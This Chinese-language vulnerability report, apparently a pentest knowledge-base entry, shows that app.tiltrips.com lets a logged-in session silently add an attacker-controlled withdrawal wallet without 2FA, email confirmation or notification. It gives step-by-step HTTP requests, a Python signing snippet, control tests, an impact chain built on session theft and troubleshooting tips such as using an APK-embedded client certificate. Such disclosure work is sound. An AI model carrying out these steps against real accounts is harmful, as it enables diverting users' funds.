# app.tiltrips.com 已登录会话静默绑定新提现钱包地址（免验证码/免 2FA/免通知）

## 结论（一句话）

`POST /api/v1/auth/wallet/link/` 的信任模型只是「有效登录会话 + 一次自控钱包对 challenge 的签名」。
不校验邮箱验证码、不要 2FA、无二次确认、绑定成功不产生任何站内通知；接口 200 后新地址立即出现在
`/api/v1/cashier/player-wallets/` 且 `is_withdrawal_enabled=true`，可被用于会话劫持后植入攻击者收款地址。

## 前置条件

- 一个有效玩家登录态：`sessionid` + `csrftoken`（随 Cookie 下发）。
- 一个自控钱包私钥（用于对 challenge message 做 EIP-191 `personal_sign`；地址可以与该账号原有钱包无关）。
- （按目标实际情况）若边缘要求 mTLS，使用 APK 内嵌的 `client.crt` / `client.key`。
- 有系统代理的环境务必 `curl --noproxy '*'` 直连，否则代理返回页会污染判定。

## 四步复现

### 1) 取一次性 challenge

```http
POST /api/v1/auth/wallet/challenge/ HTTP/1.1
Host: app.<主域>
Content-Type: application/json

{"walletType":"metamask","address":"0x<自控地址>"}
```

```json
HTTP/1.1 200 OK
{"message":"Tilt Rips Wallet Authentication ... Nonce: <nonce> ...","nonce":"<nonce>","expiresIn":300}
```

`message` 模板与注册流程相同，含 Nonce / Timestamp；`nonce` 单次有效。
注意：**验签失败也会消耗 nonce**，任何一次失败都要重新走这一步。

### 2) 对 message 签名

```python
from eth_account import Account
from eth_account.messages import encode_defunct
sig = Account.sign_message(encode_defunct(text=message), private_key=PRIVATE_KEY).signature.hex()
```

### 3) 提交绑定（关键请求）

```http
POST /api/v1/auth/wallet/link/ HTTP/1.1
Host: app.<主域>
Cookie: sessionid=<REDACTED>; csrftoken=<REDACTED>
X-CSRFToken: <REDACTED>
Origin: https://app.<主域>
Content-Type: application/json

{
  "walletType": "metamask",
  "address": "0x<自控地址>",
  "signature": "0x<personal_sign 结果>",
  "message": "<challenge 原文，逐字节一致>",
  "nonce": "<上一步 nonce>"
}
```

```json
HTTP/1.1 200 OK
{"success":true,"wallet":{"address":"0x<自控地址>","chain":"ethereum"}}
```

全程没有邮箱验证码、没有 2FA、没有二次确认弹窗。

### 4) 验证生效 + 验证静默

```http
GET /api/v1/cashier/player-wallets/ HTTP/1.1
Cookie: sessionid=<REDACTED>
```

```json
HTTP/1.1 200 OK
{"results":[ ... {"id":16281,"address":"0x<自控地址>","is_withdrawal_enabled":true,"source":"wallet"} ...],"count":3}
```

- `count` 递增（实测 2 → 3），旧地址保留不被替换 —— 属于「新增」而非「改绑」，更隐蔽。
- `is_withdrawal_enabled=true` 表示新地址**立刻可用于提现**。

```http
GET /api/v1/notifications/ HTTP/1.1
Cookie: sessionid=<REDACTED>
```

```json
HTTP/1.1 200 OK
{"success":true,"notifications":[],"total_count":0}
```

绑定时不触发任何站内通知，受害者无感知。

## 判据（必须用对照组区分「缺二次确认」与「接口未鉴权」）

| 场景 | 期望结果 | 说明 |
|---|---|---|
| 不带 Cookie 调 link | 403 `Authentication credentials were not provided` | 接口本身是要求登录的 |
| 错误私钥的签名 | 401 `Invalid signature` | 签名真的被验了 |
| 同一 nonce 第二次使用 | 401 `Invalid or expired challenge` | nonce 单次有效 |
| 正确会话 + 自控钱包正确签名 | 200 `{"success":true}` | 缺的只是「人证」以外的二次确认/通知 |

所以定性是 **broken-authentication / 缺少敏感操作二次确认与告警**，而不是未授权访问。
严重度取 medium：本身需要先拿到会话，但一旦拿到会话即可持久化改道资金，且无任何告警面。

## 影响链

1. 攻击者取得任意已登录会话（XSS / 会话固定 / 设备共用 / 恶意扩展 / cookie 窃取）。
2. 静默新增自己的收款地址并置为可提现。
3. 受害者后续正常发起提现（或攻击者直接用自己的会话来发提现），资金落到攻击者地址。
4. 账号页面上没有新增地址通知，受害者难以第一时间发现。

## 常见失败原因

- 缺 `X-CSRFToken` 或 `Origin` 不是站点自身 → 403 CSRF。
- `message` 与 challenge 原文不完全一致（首尾空白、换行、换行符类型）→ 401 `Invalid signature`。
- nonce 过期（300s）或已被上一次尝试消耗（失败也消耗）→ 401 `Invalid or expired challenge`。
- `address` 与签名所用私钥不一致 → 401。
- 走系统代理落到不同边缘节点，拿到的是代理错误页 → 所有请求先 `--noproxy '*'` 复核。

## 未覆盖 / 后续

- 本条目只证明「地址入库并置为可提现」，未实际发起提现；真正出款还要过 `cashier/withdraw`
  的邮箱验证与风控阈值（见知识库同目标提现邮箱门槛条目）。
- 地址删除/改绑是否有并发窗口（两次 link 竞争、旧地址是否会被自动切换为默认）未测。
